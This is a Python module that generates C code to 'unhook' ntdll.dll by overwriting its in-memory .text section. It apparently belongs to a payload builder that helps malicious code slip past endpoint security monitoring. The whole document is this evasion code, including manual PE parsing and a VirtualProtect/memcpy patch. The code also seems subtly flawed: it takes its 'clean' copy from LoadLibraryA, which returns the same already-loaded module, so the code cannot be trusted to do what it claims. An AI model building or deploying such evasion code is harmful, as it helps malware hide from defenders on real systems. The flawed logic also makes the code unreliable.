class _unhook_ntdll:
    def __init__(self):
        self.name = "unhook-ntdll"
        self.desc = "Unhook ntdll by restoring clean .text section from System32"

    def gen_header(self):
        return "int _unhook_ntdll(void);\nvoid _cleanup_unhook(void);"

    def gen_helpers(self):
        return """
static int _find_section(unsigned char* base, unsigned int* rva, unsigned int* size) {
    if (!base || !rva || !size) return 0;

    unsigned short dos_sig = *(unsigned short*)base;
    if (dos_sig != 0x5A4D) return 0;

    unsigned int nt_offset = *(unsigned int*)(base + 0x3C);
    if (nt_offset > 1024) return 0;

    unsigned char* nt_hdr = base + nt_offset;
    unsigned int nt_sig = *(unsigned int*)nt_hdr;
    if (nt_sig != 0x4550) return 0;

    unsigned short num_sections = *(unsigned short*)(nt_hdr + 0x06);
    unsigned short optional_header_size = *(unsigned short*)(nt_hdr + 0x14);
    unsigned char* section_hdr = nt_hdr + 0x18 + optional_header_size;

    for (unsigned short i = 0; i < num_sections; i++) {
        unsigned char* section = section_hdr + (i * 0x28);
        if (section[0] == '.' && section[1] == 't' && section[2] == 'e' && section[3] == 'x' && section[4] == 't') {
            *rva = *(unsigned int*)(section + 0x0C);
            *size = *(unsigned int*)(section + 0x08);
            return 1;
        }
    }
    return 0;
}
"""

    def gen_code(self, hash_target=None):
        return """
int _unhook_ntdll(void) {
    void* pNtdll = GetModuleHandleA("ntdll.dll");
    if (!pNtdll) return 0;

    HMODULE hClean = LoadLibraryA("C:\\\\Windows\\\\System32\\\\ntdll.dll");
    if (!hClean) return 0;

    unsigned int text_rva = 0;
    unsigned int text_size = 0;

    if (!_find_section((unsigned char*)pNtdll, &text_rva, &text_size)) {
        FreeLibrary(hClean);
        return 0;
    }

    if (!text_rva || !text_size) {
        FreeLibrary(hClean);
        return 0;
    }

    DWORD old;
    unsigned char* dst = (unsigned char*)pNtdll + text_rva;
    unsigned char* src = (unsigned char*)hClean + text_rva;

    VirtualProtect(dst, text_size, PAGE_EXECUTE_READWRITE, &old);
    memcpy(dst, src, text_size);
    VirtualProtect(dst, text_size, old, &old);

    FlushInstructionCache(GetCurrentProcess(), dst, text_size);
    FreeLibrary(hClean);
    return 1;
}

void _cleanup_unhook(void) {
}
"""
